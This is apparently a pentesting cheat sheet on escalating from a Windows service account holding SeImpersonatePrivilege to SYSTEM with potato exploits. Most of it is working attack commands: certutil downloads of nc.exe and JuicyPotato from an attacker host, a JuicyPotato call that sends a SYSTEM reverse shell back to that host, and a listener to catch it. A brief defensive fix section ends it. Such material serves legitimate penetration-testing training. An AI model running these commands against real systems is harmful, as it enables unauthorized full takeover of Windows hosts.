# Windows Token Privileges (SeImpersonate → SYSTEM)

A Windows service account (IIS/Apache/MSSQL and friends) often holds
`SeImpersonatePrivilege`. When it does, a potato-family exploit impersonates a SYSTEM token
and runs a command as `NT AUTHORITY\SYSTEM` — no kernel exploit, no password.

## Check the token first

```cmd
whoami /priv
```

```
SeImpersonatePrivilege        Impersonate a client after authentication  Enabled   ← win
SeAssignPrimaryTokenPrivilege ...                                          (also works)
```

## Stage the tools and fire

On older Windows (Server 2008/2012) JuicyPotato with a valid CLSID for the OS. Transfer
over `cmd` with `certutil` (PowerShell is often absent on these hosts), then trigger a
SYSTEM reverse shell:

```cmd
certutil -urlcache -split -f http://$KALI/nc.exe C:\Windows\Temp\nc.exe
certutil -urlcache -split -f http://$KALI/Juicy.Potato.x86.exe C:\Windows\Temp\jp.exe
C:\Windows\Temp\jp.exe -l 53375 -p cmd.exe ^
  -a "/c C:\Windows\Temp\nc.exe $KALI $PORT -e cmd" -t * -c {CLSID}
```

Catch it with `rlwrap -r nc -nlvp $PORT` → shell as SYSTEM.

**OS matters:** JuicyPotato works up to ~Server 2016; on newer builds use **PrintSpoofer**
or **RoguePotato** instead. Pick the CLSID to match the target OS.

CLSID lists and the full potato family:
[HackTricks — Windows Local Privilege Escalation](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html).

## Root cause & fix

A service runs under an account granted `SeImpersonate`, so any code execution in that
service inherits a direct path to SYSTEM.

**Fix (blue team):** run services under least-privilege virtual/managed accounts without
impersonation rights where possible; patch; and keep untrusted code out of the service in
the first place (the impersonation primitive is by-design, so the real control is not
letting an attacker run as the service account).
